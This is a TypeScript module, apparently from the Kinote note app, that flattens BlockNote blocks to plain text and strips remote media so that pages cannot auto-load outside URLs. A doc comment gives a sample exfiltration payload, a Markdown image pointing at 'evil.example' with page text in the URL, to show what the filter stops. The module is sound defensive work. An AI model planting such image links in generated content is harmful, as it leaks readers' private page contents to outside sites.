import { UNTITLED_DRAWING, drawingConfig, fileEmbedConfig } from '@kinote/contracts';

/**
 * Flattening of real BlockNote blocks (the shape `yDocToBlocks` returns:
 * `{ id, type, props, content: InlineContent[] | TableContent, children }`)
 * into plain text. Typed structurally so this package needs no BlockNote
 * dependency; BlockNote's `Block[]` is assignable to `BlockLike[]`.
 */
export interface BlockLike {
  id: string;
  type: string;
  props?: Record<string, unknown>;
  content?: unknown;
  children?: BlockLike[];
}

export interface FlatBlock {
  id: string;
  type: string;
  /** Heading level (`props.level`), headings only. */
  level?: number;
  /** Plain text of the block; a table has rows on lines, cells joined by ` | `. */
  text: string;
  /** 0 for top-level blocks, +1 per nesting level of `children`. */
  depth: number;
}

function isRecord(v: unknown): v is Record<string, unknown> {
  return typeof v === 'object' && v !== null;
}

/** Plain text of inline content (styled text, links, custom inline types). */
function inlineText(content: unknown): string {
  if (typeof content === 'string') return content;
  if (!Array.isArray(content)) return '';
  let out = '';
  for (const item of content) {
    if (typeof item === 'string') {
      out += item;
    } else if (isRecord(item)) {
      if (typeof item.text === 'string') out += item.text;
      else if (Array.isArray(item.content)) out += inlineText(item.content);
      // A page link reads as its title (`pageLinkConfig`).
      else if (item.type === 'pageLink' && isRecord(item.props)) out += String(item.props.title ?? '');
      // A mention reads as `@name` (`mentionConfig`).
      else if (item.type === 'mention' && isRecord(item.props)) out += `@${String(item.props.name ?? '')}`;
      // So does a group mention (`groupMentionConfig`).
      else if (item.type === 'groupMention' && isRecord(item.props)) out += `@${String(item.props.name ?? '')}`;
    }
  }
  return out;
}

/** A cell is either an inline array or `{ type: 'tableCell', content: [...] }`. */
function cellText(cell: unknown): string {
  if (Array.isArray(cell) || typeof cell === 'string') return inlineText(cell);
  if (isRecord(cell)) return inlineText(cell.content);
  return '';
}

function tableText(content: Record<string, unknown>): string {
  const rows = Array.isArray(content.rows) ? content.rows : [];
  return rows
    .map((row) => {
      const cells = isRecord(row) && Array.isArray(row.cells) ? row.cells : [];
      return cells.map(cellText).join(' | ');
    })
    .join('\n');
}

function blockText(content: unknown): string {
  if (isRecord(content) && !Array.isArray(content) && content.type === 'tableContent') {
    return tableText(content);
  }
  return inlineText(content);
}

/** Depth-first, document-order flattening; children follow their parent at depth + 1. */
export function flattenBlocks(blocks: BlockLike[]): FlatBlock[] {
  const out: FlatBlock[] = [];
  const walk = (list: BlockLike[], depth: number) => {
    for (const b of list) {
      // A collection view has no text of its own, and never its collection's title: the collection may be in a
      // space this page's readers can't open.
      const text =
        b.type === 'collectionView'
          ? 'Collection view'
          : b.type === drawingConfig.type
            ? String(b.props?.text || `Drawing: ${String(b.props?.title ?? '').trim() || UNTITLED_DRAWING}`)
            : b.type === fileEmbedConfig.type
              ? String(b.props?.caption ?? '')
              : blockText(b.content);
      const flat: FlatBlock = { id: b.id, type: b.type, text, depth };
      if (b.type === 'heading') {
        const level = Number(b.props?.level);
        flat.level = Number.isInteger(level) && level >= 1 ? level : 1;
      }
      out.push(flat);
      if (Array.isArray(b.children) && b.children.length > 0) walk(b.children, depth + 1);
    }
  };
  walk(blocks, 0);
  return out;
}

/**
 * A block's text with its nested children, one block per line: what the
 * routing engine and collab compare to tell whether a block changed.
 */
export function blockFullText(block: BlockLike): string {
  return flattenBlocks([block])
    .map((b) => b.text)
    .join('\n');
}

/** Block types whose `url` the browser loads by itself when the page is shown. */
const AUTO_LOADING = new Set(['image', 'video', 'audio', 'file']);

/** A URL on Kinote itself (a path, not `//host`): loading it tells no other site anything. */
function isOwnUrl(url: unknown): boolean {
  return typeof url === 'string' && url.startsWith('/') && !url.startsWith('//') && !url.startsWith('/\\');
}

/**
 * Blocks written from Markdown by the engine, an agent or the API, with every
 * image, video, audio or file block that points at another site turned into a
 * plain paragraph link to it. Such a block loads its URL for every reader, so
 * a planted `![](https://evil.example/?d=<page text>)` would send the page to
 * that site; a link only goes there when someone clicks it. Kinote's own files
 * (relative URLs) stay as they are. Nested children are walked too.
 */
export function stripRemoteMedia<T extends BlockLike>(blocks: T[]): T[] {
  return blocks.map((block) => {
    const children = block.children ? stripRemoteMedia(block.children) : block.children;
    const url = block.props?.url;
    if (!AUTO_LOADING.has(block.type) || isOwnUrl(url) || typeof url !== 'string' || url === '') {
      return { ...block, ...(children ? { children } : {}) };
    }
    const label =
      (typeof block.props?.caption === 'string' && block.props.caption) ||
      (typeof block.props?.name === 'string' && block.props.name) ||
      url;
    return {
      ...block,
      type: 'paragraph',
      props: {},
      content: [{ type: 'link', href: url, content: [{ type: 'text', text: label, styles: {} }] }],
      ...(children ? { children } : {}),
    } as T;
  });
}
